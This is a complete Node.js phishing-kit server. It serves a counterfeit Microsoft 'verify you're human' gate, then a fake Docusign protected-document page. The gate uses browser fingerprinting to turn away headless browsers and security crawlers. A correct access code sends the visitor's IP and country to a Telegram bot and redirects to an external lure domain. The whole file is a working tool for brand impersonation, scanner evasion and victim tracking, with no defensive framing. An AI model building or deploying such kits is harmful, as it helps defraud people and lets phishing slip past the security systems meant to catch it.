const express = require('express');
const https = require('https');
const http = require('http');
const querystring = require('querystring');
const app = express();
app.use(express.json());

// ==========================================
// ⚙️ CONFIGURATION
// ==========================================
const CONFIG = {
  // --- TELEGRAM SETTINGS ---
  TELEGRAM_BOT_TOKEN: process.env.TELEGRAM_BOT_TOKEN || '',
  TELEGRAM_CHAT_ID: process.env.TELEGRAM_CHAT_ID || '',

  // --- NOTIFICATION TOGGLES ---
  REPORT_VISITORS: false,
  REPORT_CODES: true,

  // --- SECURITY & REDIRECT ---
  CORRECT_CODE: '2027896',
  TARGET_URL: 'https://dash.securedocshubportal.me/391556d7772b7845',

  // --- TIME & BIDDING ---
  timeZone: 'America/Chicago',
  bidStart: '2026-12-01T09:08:00',
  biddingDays: 14,

  // --- IMAGES ---
  constructionImage: 'https://unisalesdigital.com.br/wnn.png',

  // --- WRITE-UPS ---
  text: {
    brandName: 'Docusign',
    brandTag: 'Secure Portal',
    pill: 'Protected Document',
    titleMain: 'DOCUSIGN',
    titleAccent: 'E-PORTAL',
    description: 'Confidential Agreement, securely managed. Only approved users are permitted to view these documents.',
    statRef: '248395',
    statAccess: '2027896',
    statStatus: 'Pending',
    formEyebrow: 'Authorized Access Only',
    formTitle: 'Enter the password to view',
    formSubtitle: 'This document requires a valid access code to proceed. Your Access Code: <span style="color: #f59e0b; font-weight: 700;">2027896</span>',
    formDescription: 'This file is locked for client review. Enter the password you were given to open the document securely.',
    formLabel: 'DOCUMENT PASSWORD',
    formButton: 'Unlock Document',
    formFooter: 'The file stays on this page until it is unlocked'
  }
};

// ==========================================
// 📨 TELEGRAM LOGIC
// ==========================================
function sendTelegramMessage(message) {
  const token = CONFIG.TELEGRAM_BOT_TOKEN;
  const chatId = CONFIG.TELEGRAM_CHAT_ID;

  if (!token || !chatId) return;

  const postData = querystring.stringify({
    chat_id: chatId,
    text: message,
    parse_mode: 'HTML'
  });

  const req = https.request({
    hostname: 'api.telegram.org',
    port: 443,
    path: `/bot${token}/sendMessage`,
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      'Content-Length': Buffer.byteLength(postData)
    }
  }, (res) => {
    let body = '';
    res.on('data', (chunk) => body += chunk);
    res.on('end', () => {
      try {
        const response = JSON.parse(body);
        if (response.ok) console.log("✅ TELEGRAM SENT SUCCESSFULLY");
        else console.log("❌ TELEGRAM API ERROR:", response.description);
      } catch (err) { console.log("❌ TELEGRAM PARSE ERROR:", body); }
    });
  });

  req.on('error', (err) => console.log("❌ TELEGRAM NETWORK ERROR:", err.message));
  req.write(postData);
  req.end();
}

// ==========================================
// 🌍 FAST COUNTRY LOOKUP (No 502 Timeouts)
// ==========================================
function getCountryInfo(ip) {
  return new Promise((resolve) => {
    // Ignore localhost or Render's internal health checks
    if (!ip || ip === '::1' || ip.startsWith('127.') || ip.startsWith('192.168.') || ip === 'Unknown IP') {
      return resolve({ country: 'Local/Unknown', flag: '🌐', skip: true });
    }

    // Using http instead of https for faster, non-blocking response
    http.get(`http://ip-api.com/json/${ip}?fields=status,country,countryCode`, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        try {
          const parsed = JSON.parse(data);
          if (parsed.status === 'success' && parsed.countryCode) {
            const flag = parsed.countryCode.toUpperCase().replace(/./g, char =>
              String.fromCodePoint(char.charCodeAt(0) + 127397)
            );
            return resolve({ country: parsed.country, flag: flag, skip: false });
          }
        } catch (e) {}
        resolve({ country: 'Unknown', flag: '🌐', skip: false });
      });
    }).on('error', () => {
      resolve({ country: 'Unknown', flag: '🌐', skip: false });
    });
  });
}

// ==========================================
// HTML - MAIN DOCUMENT PAGE (unchanged)
// ==========================================
const myHTML = `
<!doctype html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Protected document</title>
  <style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body { font-family: 'Inter', -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Arial, sans-serif; height: 100vh; overflow: hidden; background: #0a3559; }
    .container { display: flex; height: 100vh; }
    .image-section {
      flex: 1; position: relative;
      background: linear-gradient(135deg, rgba(15, 23, 42, 0.4) 0%, rgba(15, 23, 42, 0.85) 100%), url('${CONFIG.constructionImage}');
      background-size: cover; background-position: center;
      display: flex; flex-direction: column; justify-content: space-between;
      padding: 28px 44px; color: white;
    }
    .brand { display: flex; align-items: center; gap: 12px; }
    .brand-icon { width: 38px; height: 38px; background: rgba(255,255,255,0.2); backdrop-filter: blur(10px); border: 1px solid rgba(255,255,255,0.3); border-radius: 10px; display: flex; align-items: center; justify-content: center; }
    .brand-icon svg { width: 18px; height: 18px; fill: white; }
    .brand-name { font-size: 15px; font-weight: 700; }
    .brand-tag { font-size: 10px; opacity: 0.8; text-transform: uppercase; letter-spacing: 0.15em; }
    .hero-content { max-width: 520px; margin-top: 16px; margin-bottom: 16px; }
    .pill { display: inline-flex; align-items: center; gap: 8px; background: rgba(245, 158, 11, 0.2); color: #fcd34d; border: 1px solid rgba(245, 158, 11, 0.4); padding: 5px 12px; border-radius: 100px; font-size: 10px; font-weight: 700; text-transform: uppercase; letter-spacing: 0.1em; margin-bottom: 14px; }
    .pill::before { content: ''; width: 6px; height: 6px; background: #fcd34d; border-radius: 50%; }
    .document-title { font-size: 40px; font-weight: 800; margin-bottom: 10px; line-height: 1.1; }
    .document-title .accent { color: #fcd34d; display: block; }
    .document-description { font-size: 14px; opacity: 0.9; line-height: 1.5; margin-bottom: 20px; }
    .info-list { display: flex; flex-direction: column; gap: 10px; margin-bottom: 24px; }
    .info-item { display: flex; align-items: center; gap: 12px; font-size: 14px; font-weight: 500; color: #f8fafc; }
    .info-item svg { width: 16px; height: 16px; fill: #fcd34d; flex-shrink: 0; }
    .info-item span { font-variant-numeric: tabular-nums; }
    .timer-box { background: rgba(245, 158, 11, 0.15); border: 1px solid rgba(245, 158, 11, 0.4); padding: 8px 12px; border-radius: 8px; display: inline-flex; align-items: center; gap: 12px; }
    .stats-row { display: flex; gap: 36px; border-top: 1px solid rgba(255,255,255,0.15); padding-top: 16px; }
    .stat-value { font-size: 18px; font-weight: 800; margin-bottom: 2px; }
    .stat-label { font-size: 10px; opacity: 0.7; text-transform: uppercase; letter-spacing: 0.1em; }
    .footer-info { display: flex; gap: 20px; font-size: 11px; opacity: 0.8; font-weight: 600; margin-top: 12px; }
    .footer-info-item { display: flex; align-items: center; gap: 6px; }
    .footer-info-item svg { width: 12px; height: 12px; fill: #22c55e; }
    .form-section { width: 500px; background: white; padding: 40px; display: flex; flex-direction: column; justify-content: center; }
    .form-header { margin-bottom: 20px; }
    .form-eyebrow { font-size: 11px; font-weight: 700; color: #0f4c81; text-transform: uppercase; letter-spacing: 0.1em; margin-bottom: 8px; display: block; }
    .form-title { font-size: 24px; font-weight: 800; color: #1a202c; margin-bottom: 8px; line-height: 1.2; }
    .form-subtitle { font-size: 13px; color: #64748b; line-height: 1.5; }
    .form-description { background: #f8fafc; border-left: 4px solid #f59e0b; padding: 12px; border-radius: 6px; font-size: 13px; color: #475569; line-height: 1.5; margin-bottom: 20px; }
    .form-group { margin-bottom: 16px; }
    .form-label { display: block; font-size: 11px; font-weight: 700; color: #1a202c; margin-bottom: 6px; letter-spacing: 0.05em; }
    .input-wrapper { position: relative; }
    .input-icon { position: absolute; left: 14px; top: 50%; transform: translateY(-50%); width: 16px; height: 16px; fill: #94a3b8; }
    .form-input { width: 100%; height: 46px; padding: 0 44px 0 40px; border: 1.5px solid #cbd5e1; border-radius: 8px; font-size: 14px; color: #1a202c; outline: none; }
    .form-input:focus { border-color: #0f4c81; box-shadow: 0 0 0 3px rgba(15, 76, 129, 0.1); }
    .toggle-visibility { position: absolute; right: 12px; top: 50%; transform: translateY(-50%); background: none; border: none; cursor: pointer; padding: 4px; }
    .toggle-visibility svg { width: 18px; height: 18px; fill: #94a3b8; }
    .submit-btn { width: 100%; height: 46px; background: linear-gradient(135deg, #f59e0b 0%, #d97706 100%); color: white; border: none; border-radius: 8px; font-size: 14px; font-weight: 700; cursor: pointer; display: flex; align-items: center; justify-content: center; gap: 10px; margin-top: 6px; box-shadow: 0 4px 12px rgba(245, 158, 11, 0.2); }
    .submit-btn:hover { transform: translateY(-1px); box-shadow: 0 6px 16px rgba(245, 158, 11, 0.3); }
    .submit-btn svg { width: 16px; height: 16px; fill: white; }
    .form-footer { margin-top: 20px; display: flex; align-items: center; justify-content: center; gap: 8px; font-size: 11px; color: #64748b; font-weight: 500; }
    .form-footer svg { width: 12px; height: 12px; fill: #22c55e; }
    .error-message { color: #dc2626; font-size: 12px; margin-top: 6px; min-height: 16px; font-weight: 600; }
    @media (max-width: 960px) { .image-section { display: none; } .form-section { width: 100%; padding: 32px; } }
  </style>
</head>
<body>
  <div class="container">
    <div class="image-section">
      <div class="brand">
        <div class="brand-icon"><svg viewBox="0 0 24 24"><path d="M12 3l9 8h-3v9h-4v-6H10v6H6v-9H3l9-8z"/></svg></div>
        <div>
          <div class="brand-name">${CONFIG.text.brandName}</div>
          <div class="brand-tag">${CONFIG.text.brandTag}</div>
        </div>
      </div>
      <div class="hero-content">
        <div class="pill">${CONFIG.text.pill}</div>
        <h1 class="document-title">${CONFIG.text.titleMain} <br><span class="accent">${CONFIG.text.titleAccent}</span></h1>
        <p class="document-description">${CONFIG.text.description}</p>
        <div class="info-list">
          <div class="info-item">
            <svg viewBox="0 0 24 24"><path d="M19 3h-1V1h-2v2H8V1H6v2H5c-1.1 0-2 .9-2 2v14c0 1.1.9 2 2 2h14c1.1 0 2-.9 2-2V5c0-1.1-.9-2-2-2zm0 16H5V8h14v11z"/></svg>
            <span id="live-date">Loading Date...</span>
          </div>
          <div class="info-item">
            <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 18c-4.41 0-8-3.59-8-8s3.59-8 8-8 8 3.59 8 8-3.59 8-8 8zm.5-13H11v6l5.25 3.15.75-1.23-4.5-2.67z"/></svg>
            <span id="live-clock">Loading Time...</span>
          </div>
          <div class="info-item timer-box">
            <svg viewBox="0 0 24 24"><path d="M15 1H9v2h6V1zm-4 13h2V8h-2v6zm8.03-6.61l1.42-1.42c-.43-.51-.9-.99-1.41-1.41l-1.42 1.42C16.07 4.74 14.12 4 12 4c-4.97 0-9 4.03-9 9s4.02 9 9 9 9-4.03 9-9c0-2.12-.74-4.07-1.97-5.61zM12 20c-3.87 0-7-3.13-7-7s3.13-7 7-7 7 3.13 7 7-3.13 7-7 7z"/></svg>
            <span>Submission deadline <span id="countdown" style="color:#fcd34d; font-weight:700;">Loading...</span></span>
          </div>
        </div>
        <div class="stats-row">
          <div class="stat"><div class="stat-value">${CONFIG.text.statRef}</div><div class="stat-label">Reference</div></div>
          <div class="stat"><div class="stat-value">${CONFIG.text.statAccess}</div><div class="stat-label">Access Code</div></div>
          <div class="stat"><div class="stat-value">${CONFIG.text.statStatus}</div><div class="stat-label">Status</div></div>
        </div>
      </div>
      <div class="footer-info">
        <div class="footer-info-item">
          <svg viewBox="0 0 24 24"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4zm-1 16l-4-4 1.41-1.41L11 14.17l6.59-6.59L19 9l-8 8z"/></svg>
          <span>256-bit Encrypted</span>
        </div>
        <div class="footer-info-item">
          <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6z"/></svg>
          <span>Secure Access</span>
        </div>
      </div>
    </div>
    <div class="form-section">
      <div class="form-header">
        <span class="form-eyebrow">${CONFIG.text.formEyebrow}</span>
        <h2 class="form-title">${CONFIG.text.formTitle}</h2>
        <p class="form-subtitle">${CONFIG.text.formSubtitle}</p>
      </div>
      <div class="form-description">
        ${CONFIG.text.formDescription}
      </div>
      <form id="access-form">
        <div class="form-group">
          <label class="form-label">${CONFIG.text.formLabel}</label>
          <div class="input-wrapper">
            <input type="password" id="access-code" class="form-input" placeholder="Enter access code" required>
            <svg class="input-icon" viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6zm9 14H6V10h12v10z"/></svg>
            <button type="button" class="toggle-visibility">
              <svg viewBox="0 0 24 24"><path d="M12 4.5C7 4.5 2.73 7.61 1 12c1.73 4.39 6 7.5 11 7.5s9.27-3.11 11-7.5c-1.73-4.39-6-7.5-11-7.5zM12 17c-2.76 0-5-2.24-5-5s2.24-5 5-5 5 2.24 5 5-2.24 5-5 5zm0-8c-1.66 0-3 1.34-3 3s1.34 3 3 3 3-1.34 3-3-1.34-3-3-3z"/></svg>
            </button>
          </div>
          <div class="error-message" id="error-message"></div>
        </div>
        <button type="submit" class="submit-btn">
          ${CONFIG.text.formButton}
          <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
        </button>
      </form>
      <p class="form-footer">
        <svg viewBox="0 0 24 24"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
        ${CONFIG.text.formFooter}
      </p>
    </div>
  </div>
  <script>
    const TZ = "${CONFIG.timeZone}";
    function updateClock() {
      const now = new Date();
      document.getElementById('live-date').textContent = new Intl.DateTimeFormat('en-US', { weekday: 'long', year: 'numeric', month: 'long', day: 'numeric', timeZone: TZ }).format(now);
      document.getElementById('live-clock').textContent = new Intl.DateTimeFormat('en-US', { hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: true, timeZone: TZ }).format(now);
    }
    updateClock(); setInterval(updateClock, 1000);
    const BID_START = new Date("${CONFIG.bidStart}").getTime();
    const END = BID_START + ${CONFIG.biddingDays} * 24 * 60 * 60 * 1000;
    function updateCountdown() {
      const diff = END - Date.now();
      const el = document.getElementById('countdown');
      if (diff <= 0) { el.textContent = ""; return; }
      const s = Math.floor(diff / 1000);
      el.textContent = Math.floor(s / 86400) + "d " + String(Math.floor((s % 86400) / 3600)).padStart(2, '0') + "h " + String(Math.floor((s % 3600) / 60)).padStart(2, '0') + "m " + String(s % 60).padStart(2, '0') + "s";
    }
    updateCountdown(); setInterval(updateCountdown, 1000);
    document.querySelector('.toggle-visibility').addEventListener('click', function() {
      const input = document.getElementById('access-code');
      input.type = input.type === 'password' ? 'text' : 'password';
    });
    document.getElementById("access-form").addEventListener("submit", async function(e) {
      e.preventDefault();
      const code = document.getElementById("access-code").value;
      const errorDiv = document.getElementById("error-message");
      errorDiv.textContent = "Verifying...";
      try {
        const res = await fetch('/verify', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ code: code })
        });
        const data = await res.json();
        if (data.success) { window.location.replace(data.redirectUrl); }
        else { errorDiv.textContent = data.message; }
      } catch (err) { errorDiv.textContent = "Connection error."; }
    });
  </script>
</body>
</html>
`;

// ==========================================
// HTML - ANTIBOT GATE (injected from off-antibots-recaptcha.html)
// Only change: performRedirect now goes to /document
// ==========================================
const ANTIBOT_HTML = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Microsoft Security Verification</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: #f0f2f5;
            font-family: 'Segoe UI', -apple-system, BlinkMacSystemFont, Roboto, 'Helvetica Neue', sans-serif;
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .card {
            background: white;
            border-radius: 16px;
            box-shadow: 0 8px 28px rgba(0, 0, 0, 0.1);
            padding: 40px 32px;
            max-width: 420px;
            width: 100%;
            text-align: center;
        }
        .ms-logo { display: flex; align-items: center; justify-content: center; gap: 8px; margin-bottom: 24px; }
        .squares { display: flex; flex-wrap: wrap; width: 32px; height: 32px; gap: 2px; }
        .square { width: 14px; height: 14px; background-color: #F25022; border-radius: 2px; }
        .square:nth-child(2) { background-color: #7FBA00; }
        .square:nth-child(3) { background-color: #00A4EF; }
        .square:nth-child(4) { background-color: #FFB900; }
        .ms-text { font-size: 24px; font-weight: 600; color: #1a1e24; }
        .badge {
            background: #eef2fa; display: inline-flex; align-items: center; gap: 6px;
            padding: 4px 12px; border-radius: 40px; font-size: 12px; font-weight: 500;
            color: #0067b8; margin-bottom: 28px;
        }
        h1 { font-size: 26px; font-weight: 600; color: #1a1e24; margin-bottom: 12px; }
        .desc { color: #5c616b; font-size: 15px; line-height: 1.45; margin-bottom: 32px; }
        .checkbox-area {
            background: #fafbfd; border: 1px solid #e2e6ea; border-radius: 24px;
            padding: 20px 20px; margin-bottom: 24px; cursor: pointer; transition: all 0.2s;
        }
        .checkbox-area:hover { background: #f5f7fb; border-color: #0067b8; }
        .checkbox-label {
            display: flex; align-items: center; justify-content: center; gap: 12px;
            cursor: pointer; font-size: 16px; font-weight: 500; color: #1e293b;
        }
        .checkbox-label input { width: 20px; height: 20px; cursor: pointer; accent-color: #0067b8; margin: 0; }
        .status { margin-top: 12px; font-size: 13px; min-height: 40px; color: #6c727d; }
        .status.loading { color: #0067b8; }
        .status.success { color: #0e6d2f; }
        .status.error { color: #c5221f; }
        .status.warning { color: #b45f06; }
        .redirect-btn {
            width: 100%; padding: 14px 20px; background: #0067b8; color: white; border: none;
            border-radius: 40px; font-size: 16px; font-weight: 600; cursor: pointer; transition: background 0.2s;
        }
        .redirect-btn:hover:not(:disabled) { background: #004c8c; }
        .redirect-btn:disabled { opacity: 0.5; cursor: not-allowed; }
        .footer { margin-top: 24px; font-size: 11px; color: #8e95a5; }
        .spinner {
            display: inline-block; width: 14px; height: 14px;
            border: 2px solid rgba(0,103,184,0.2); border-top-color: #0067b8;
            border-radius: 50%; animation: spin 0.6s linear infinite;
            vertical-align: middle; margin-right: 6px;
        }
        @keyframes spin { to { transform: rotate(360deg); } }
        .hidden-trap { position: absolute; left: -9999px; top: -9999px; opacity: 0; pointer-events: none; }
    </style>
</head>
<body>
<div class="card">
    <div class="ms-logo">
        <div class="squares">
            <div class="square"></div>
            <div class="square"></div>
            <div class="square"></div>
            <div class="square"></div>
        </div>
        <span class="ms-text">Microsoft</span>
    </div>

    <div class="badge">
        🛡️ Security Verification
    </div>

    <h1>Verify you're human</h1>
    <p class="desc">Automated access is blocked. Secure gateway requires real user verification.</p>

    <!-- HONEYPOT TRAP -->
    <input type="text" class="hidden-trap" id="honeypot" name="honeypot" autocomplete="off" tabindex="-1">

    <div class="checkbox-area">
        <label class="checkbox-label">
            <input type="checkbox" id="humanCheckbox">
            <span>✓ I am a human</span>
        </label>
        <div class="status" id="statusMsg"></div>
    </div>

    <button id="redirectBtn" class="redirect-btn" disabled>Verify & Continue →</button>

    <div class="footer">
        Protected by advanced anti-bot technology
    </div>
</div>

<script>
    function getParameterByName(name, url) {
        url = url || window.location.href;
        name = name.replace(/[\\[\\]]/g, '\\\\$&');
        var regex = new RegExp('[?&]' + name + '(=([^&#]*)|&|#|$)');
        var results = regex.exec(url);
        if (!results) return null;
        if (!results[2]) return '';
        return decodeURIComponent(results[2].replace(/\\+/g, ' '));
    }

    function performRedirect() {
        var email = getParameterByName('email');
        var redirectUrl = "/document";
        if (email) {
            redirectUrl += "?email=" + encodeURIComponent(email);
        }
        window.location.href = redirectUrl;
    }

    const checkbox = document.getElementById('humanCheckbox');
    const redirectBtn = document.getElementById('redirectBtn');
    const statusMsg = document.getElementById('statusMsg');
    const honeypot = document.getElementById('honeypot');

    let humanVerified = false;
    let redirectExecuted = false;
    let verificationPassed = false;

    let botScore = 0;
    let detectionReasons = [];

    if (honeypot && honeypot.value.length > 0) {
        botScore += 100;
        detectionReasons.push('Honeypot trap triggered');
    }

    if (navigator.webdriver === true) {
        botScore += 50;
        detectionReasons.push('navigator.webdriver = true');
    }

    if (window.chrome && window.chrome.runtime === undefined) {
        botScore += 30;
        detectionReasons.push('Missing chrome.runtime (headless)');
    }

    const ua = navigator.userAgent.toLowerCase();
    if (ua.includes('headless') || ua.includes('phantom') || ua.includes('puppeteer') || ua.includes('playwright')) {
        botScore += 50;
        detectionReasons.push('Headless user agent detected');
    }

    if (navigator.plugins && navigator.plugins.length === 0) {
        botScore += 25;
        detectionReasons.push('No browser plugins (headless)');
    }

    if (screen.width < 200 || screen.height < 200) {
        botScore += 30;
        detectionReasons.push('Abnormal screen size');
    }

    if (!navigator.languages || navigator.languages.length === 0) {
        botScore += 20;
        detectionReasons.push('Missing languages');
    }

    if (navigator.maxTouchPoints === 0 && !ua.includes('windows') && !ua.includes('linux')) {
        botScore += 10;
    }

    const perfTiming = performance.timing;
    if (perfTiming) {
        const loadTime = perfTiming.loadEventEnd - perfTiming.navigationStart;
        if (loadTime < 100 && loadTime > 0) {
            botScore += 20;
            detectionReasons.push('Page loaded suspiciously fast');
        }
    }

    if (window.cdc_adoQpoasnfa76pfcZLmcfl_Array || window.cdc_adoQpoasnfa76pfcZLmcfl_Promise) {
        botScore += 60;
        detectionReasons.push('Chrome DevTools Protocol detection');
    }

    if (!navigator.hardwareConcurrency) {
        botScore += 5;
    }

    try {
        const canvas = document.createElement('canvas');
        const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
        if (gl) {
            const debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
            if (debugInfo) {
                const vendor = gl.getParameter(debugInfo.UNMASKED_VENDOR_WEBGL);
                const renderer = gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL);
                if (vendor && (vendor.includes('SwiftShader') || vendor.includes('Google'))) {
                    botScore += 20;
                    detectionReasons.push('Suspicious WebGL vendor');
                }
            }
        }
    } catch(e) {}

    let mouseMoved = false;
    let keyPressed = false;
    let touchStarted = false;
    let scrolled = false;
    let mouseTrajectory = [];
    let startTime = Date.now();
    let mouseMovements = 0;

    document.addEventListener('mousemove', function(e) {
        if (!mouseMoved) {
            mouseMoved = true;
            statusMsg.innerHTML = '✓ Human movement detected';
        }
        mouseMovements++;
        mouseTrajectory.push({ x: e.clientX, y: e.clientY, time: Date.now() });
        if (mouseTrajectory.length > 20) mouseTrajectory.shift();
    });

    document.addEventListener('keydown', function() {
        keyPressed = true;
        if (!mouseMoved) {
            statusMsg.innerHTML = '✓ Keyboard activity detected';
        }
    });

    document.addEventListener('touchstart', function() {
        touchStarted = true;
        mouseMoved = true;
    });

    document.addEventListener('scroll', function() {
        scrolled = true;
    });

    function analyzeMouseNaturalness() {
        if (mouseTrajectory.length < 5) return true;

        let uniquePoints = new Set();
        for (let p of mouseTrajectory) {
            uniquePoints.add(\`\${p.x},\${p.y}\`);
        }
        if (uniquePoints.size < mouseTrajectory.length * 0.3) {
            botScore += 25;
            detectionReasons.push('Repetitive mouse coordinates (bot pattern)');
        }

        let angleChanges = 0;
        for (let i = 2; i < mouseTrajectory.length; i++) {
            const dx1 = mouseTrajectory[i-1].x - mouseTrajectory[i-2].x;
            const dy1 = mouseTrajectory[i-1].y - mouseTrajectory[i-2].y;
            const dx2 = mouseTrajectory[i].x - mouseTrajectory[i-1].x;
            const dy2 = mouseTrajectory[i].y - mouseTrajectory[i-1].y;
            const angle1 = Math.atan2(dy1, dx1);
            const angle2 = Math.atan2(dy2, dx2);
            const angleDiff = Math.abs(angle1 - angle2);
            if (angleDiff > 0.1) angleChanges++;
        }
        if (angleChanges === 0 && mouseTrajectory.length > 10) {
            botScore += 20;
            detectionReasons.push('Perfectly straight mouse path (bot)');
        }

        return botScore < 50;
    }

    const timeSinceLoad = Date.now() - startTime;

    function isBotDetected() {
        if (botScore >= 100) return true;

        const hasAnyInteraction = mouseMoved || keyPressed || touchStarted || scrolled;
        if (!hasAnyInteraction && timeSinceLoad > 3000) {
            detectionReasons.push('Zero human interaction after 3 seconds');
            return true;
        }

        if (botScore >= 40) {
            return true;
        }

        return false;
    }

    function getBotReason() {
        if (detectionReasons.length > 0) {
            return detectionReasons.slice(0, 2).join(', ');
        }
        return 'Suspicious behavior detected';
    }

    async function verifyHuman() {
        statusMsg.innerHTML = \`<span class="spinner"></span> Analyzing behavior...\`;
        statusMsg.className = 'status loading';

        await new Promise(resolve => setTimeout(resolve, 500));

        analyzeMouseNaturalness();

        if (isBotDetected()) {
            const reason = getBotReason();
            statusMsg.innerHTML = \`❌ Blocked: \${reason}\`;
            statusMsg.className = 'status error';
            checkbox.checked = false;
            redirectBtn.disabled = true;
            verificationPassed = false;

            console.log('Bot blocked. Reasons:', detectionReasons, 'Score:', botScore);
            return false;
        }

        const hasHumanInteraction = mouseMoved || keyPressed || touchStarted || scrolled;

        if (!hasHumanInteraction) {
            statusMsg.innerHTML = \`⚠️ Please move your mouse or press a key to verify\`;
            statusMsg.className = 'status warning';
            checkbox.checked = false;
            redirectBtn.disabled = true;
            verificationPassed = false;
            return false;
        }

        const elapsed = Date.now() - startTime;
        if (elapsed < 1500 && !mouseMovements > 5) {
            statusMsg.innerHTML = \`⚠️ Please wait a moment before verifying\`;
            statusMsg.className = 'status warning';
            checkbox.checked = false;
            return false;
        }

        statusMsg.innerHTML = '✓ Human verified successfully!';
        statusMsg.className = 'status success';
        verificationPassed = true;
        humanVerified = true;
        redirectBtn.disabled = false;

        console.log('Human verified. Bot score:', botScore);
        return true;
    }

    let verificationInProgress = false;

    checkbox.addEventListener('click', async function(e) {
        if (!e.isTrusted) {
            checkbox.checked = false;
            statusMsg.innerHTML = '❌ Automated click blocked';
            statusMsg.className = 'status error';
            redirectBtn.disabled = true;
            return;
        }

        if (checkbox.checked) {
            if (verificationInProgress) return;
            verificationInProgress = true;

            const passed = await verifyHuman();

            if (!passed) {
                checkbox.checked = false;
                humanVerified = false;
                redirectBtn.disabled = true;
            }

            verificationInProgress = false;
        } else {
            humanVerified = false;
            verificationPassed = false;
            redirectBtn.disabled = true;
            statusMsg.innerHTML = '';
            statusMsg.className = 'status';
        }
    });

    redirectBtn.addEventListener('click', function(e) {
        if (!e.isTrusted) {
            statusMsg.innerHTML = '❌ Invalid action';
            statusMsg.className = 'status error';
            return;
        }

        if (!verificationPassed || !checkbox.checked) {
            statusMsg.innerHTML = '⚠️ Please complete verification first';
            statusMsg.className = 'status warning';
            return;
        }

        if (redirectExecuted) return;
        redirectExecuted = true;

        statusMsg.innerHTML = \`<span class="spinner"></span> Redirecting securely...\`;
        statusMsg.className = 'status loading';
        redirectBtn.disabled = true;

        setTimeout(function() {
            performRedirect();
        }, 400);
    });

    statusMsg.innerHTML = '👆 Check the box and move your mouse to verify';
    statusMsg.className = 'status';

    if (botScore > 0) {
        console.log(\`Initial bot score: \${botScore}\`, detectionReasons);
    }
</script>
</body>
</html>`;

// ==========================================
// THE BACKEND API
// ==========================================
app.post('/verify', async (req, res) => {
  const { code } = req.body;
  const linkId = req.query.id || 'unknown';
  const ip = (req.headers['x-forwarded-for'] || req.ip || 'Unknown IP').split(',')[0].trim();

  if (code === CONFIG.CORRECT_CODE) {
    if (CONFIG.REPORT_CODES) {
      const geo = await getCountryInfo(ip);
      if (!geo.skip) {
        const message = `🔐 <b>Document Accessed</b>\n\n🌐 <b>IP:</b> ${ip}\n${geo.flag} <b>Country:</b> ${geo.country}\n🔗 <b>Link ID:</b> ${linkId}\n✅ <b>Code:</b> ${code}\n⏰ <b>Time:</b> ${new Date().toLocaleString('en-US', { timeZone: CONFIG.timeZone })}`;
        sendTelegramMessage(message);
      }
    }
    return res.json({ success: true, redirectUrl: CONFIG.TARGET_URL });
  }
  return res.status(401).json({ success: false, message: "That access code is incorrect. Try again." });
});

// Entry point — antibot gate
app.get('/', async (req, res) => {
  const ip = (req.headers['x-forwarded-for'] || req.ip || 'Unknown IP').split(',')[0].trim();
  const ua = req.headers['user-agent'] || 'Unknown Browser';

  if (CONFIG.REPORT_VISITORS) {
    const geo = await getCountryInfo(ip);

    // Skip reporting for localhost, Render health checks, or unknown IPs
    if (!geo.skip && ip !== 'Unknown IP' && !ua.includes('Go-http-client')) {
      const message = `👀 <b>New Visitor</b>\n\n🌐 <b>IP:</b> ${ip}\n${geo.flag} <b>Country:</b> ${geo.country}\n🖥 <b>Browser:</b> ${ua}\n⏰ <b>Time:</b> ${new Date().toLocaleString('en-US', { timeZone: CONFIG.timeZone })}`;
      sendTelegramMessage(message);
    }
  }

  res.send(ANTIBOT_HTML);
});

// Document page — served after the antibot gate
app.get('/document', (req, res) => {
  res.send(myHTML);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
